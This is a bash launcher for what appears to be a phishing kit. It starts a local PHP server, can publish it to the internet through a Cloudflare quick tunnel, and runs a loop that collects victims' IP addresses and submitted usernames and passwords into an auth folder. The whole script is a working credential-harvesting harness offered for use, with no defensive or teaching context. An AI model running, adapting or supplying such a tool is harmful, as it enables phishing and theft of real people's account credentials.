#!/usr/bin/env bash

__version__="2.3.5"
HOST='127.0.0.1'
PORT='8080'

RED="$(printf '\033[31m')"
GREEN="$(printf '\033[32m')"
ORANGE="$(printf '\033[33m')"
CYAN="$(printf '\033[36m')"
WHITE="$(printf '\033[37m')"
RESET="$(printf '\033[0m')"

BASE_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$BASE_DIR" || exit 1

mkdir -p .server .server/www auth

PHP_PID=""
TUNNEL_PID=""

reset_color() {
	if command -v tput >/dev/null 2>&1; then
		tput sgr0 2>/dev/null || true
		tput op 2>/dev/null || true
	fi
	printf '%s' "$RESET"
}

cleanup() {
	[[ -n "$TUNNEL_PID" ]] && kill "$TUNNEL_PID" >/dev/null 2>&1 || true
	[[ -n "$PHP_PID" ]] && kill "$PHP_PID" >/dev/null 2>&1 || true
	reset_color
}

on_interrupt() {
	printf '\n\n%s[!] Program Interrupted.%s\n\n' "$RED" "$RESET"
	cleanup
	exit 0
}

trap on_interrupt INT TERM
trap cleanup EXIT

install_pkg() {
	local pkg="$1"
	if command -v "$pkg" >/dev/null 2>&1; then
		return 0
	fi

	printf '%s[+] Installing %s...%s\n' "$GREEN" "$pkg" "$RESET"
	if command -v apk >/dev/null 2>&1; then
		apk add --no-cache "$pkg"
	elif command -v pkg >/dev/null 2>&1; then
		pkg install -y "$pkg"
	elif command -v apt-get >/dev/null 2>&1; then
		apt-get update -qq && apt-get install -y "$pkg"
	else
		printf '%s[!] Unsupported package manager. Install %s manually.%s\n' "$RED" "$pkg" "$RESET"
		return 1
	fi
}

check_deps() {
	install_pkg php || exit 1
	install_pkg curl || true
	install_pkg unzip || true
	if ! command -v tput >/dev/null 2>&1 && command -v apk >/dev/null 2>&1; then
		apk add --no-cache ncurses >/dev/null 2>&1 || true
	fi
}

choose_port() {
	local ans custom
	printf '\n'
	read -r -n1 -p "${RED}[${WHITE}?${RED}]${ORANGE} Custom port? [y/N]: ${WHITE}" ans
	printf '\n'
	if [[ "${ans,,}" == "y" ]]; then
		read -r -p "${RED}[${WHITE}-${RED}]${ORANGE} Enter port [1024-65535] (default ${PORT}): ${WHITE}" custom
		if [[ "$custom" =~ ^[0-9]+$ ]] && (( custom >= 1024 && custom <= 65535 )); then
			PORT="$custom"
		else
			printf '%s[!] Invalid port, keeping %s.%s\n' "$RED" "$PORT" "$RESET"
		fi
	fi
}

start_php_server() {
	local docroot="${1:-$BASE_DIR/.server/www}"
	mkdir -p "$docroot"
	php -S "${HOST}:${PORT}" -t "$docroot" >/dev/null 2>&1 &
	PHP_PID=$!
	sleep 1
	if ! kill -0 "$PHP_PID" 2>/dev/null; then
		printf '%s[!] Failed to start PHP server on %s:%s%s\n' "$RED" "$HOST" "$PORT" "$RESET"
		exit 1
	fi
	printf '%s[+] PHP server running at http://%s:%s%s\n' "$GREEN" "$HOST" "$PORT" "$RESET"
}

download_32bit_cloudflared() {
	local target="$BASE_DIR/.server/cloudflared"
	if [[ -x "$target" ]]; then
		return 0
	fi
	printf '%s[+] Downloading 32-bit (linux-386) cloudflared...%s\n' "$CYAN" "$RESET"
	curl -fsSL "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-386" -o "$target"
	chmod +x "$target"
}

start_cloudflared_tunnel() {
	local log_file="$BASE_DIR/.server/.cld.log"
	rm -f "$log_file"
	download_32bit_cloudflared
	"$BASE_DIR/.server/cloudflared" tunnel --url "http://${HOST}:${PORT}" --logfile "$log_file" >/dev/null 2>&1 &
	TUNNEL_PID=$!

	local url=""
	for _ in $(seq 1 20); do
		sleep 1
		url="$(grep -o 'https://[-0-9a-z]*\.trycloudflare\.com' "$log_file" 2>/dev/null | head -n1 || true)"
		[[ -n "$url" ]] && break
	done

	if [[ -n "$url" ]]; then
		printf '%s[+] Tunnel URL: %s%s\n' "$GREEN" "$url" "$RESET"
	else
		printf '%s[!] Could not detect trycloudflare URL yet. Check %s%s\n' "$ORANGE" "$log_file" "$RESET"
	fi
}

monitor_loop() {
	printf '%s[-] Listening on http://%s:%s — press Ctrl+C (^C) to stop.%s\n' "$CYAN" "$HOST" "$PORT" "$RESET"
	while true; do
		if [[ -f "$BASE_DIR/.server/www/ip.txt" ]]; then
			printf '%s[+] Captured IP event:%s\n' "$GREEN" "$RESET"
			cat "$BASE_DIR/.server/www/ip.txt" >> "$BASE_DIR/auth/ip.txt"
			rm -f "$BASE_DIR/.server/www/ip.txt"
		fi
		if [[ -f "$BASE_DIR/.server/www/usernames.txt" ]]; then
			printf '%s[+] Captured credentials event:%s\n' "$GREEN" "$RESET"
			cat "$BASE_DIR/.server/www/usernames.txt" >> "$BASE_DIR/auth/usernames.dat"
			rm -f "$BASE_DIR/.server/www/usernames.txt"
		fi
		sleep 1
	done
}

main() {
	check_deps
	choose_port
	start_php_server "$BASE_DIR/.server/www"

	printf '\n1) Localhost only\n2) Cloudflare Quick Tunnel (32-bit)\n'
	read -r -p "Select mode [1/2]: " mode
	if [[ "$mode" == "2" ]]; then
		start_cloudflared_tunnel
	fi

	monitor_loop
}

main
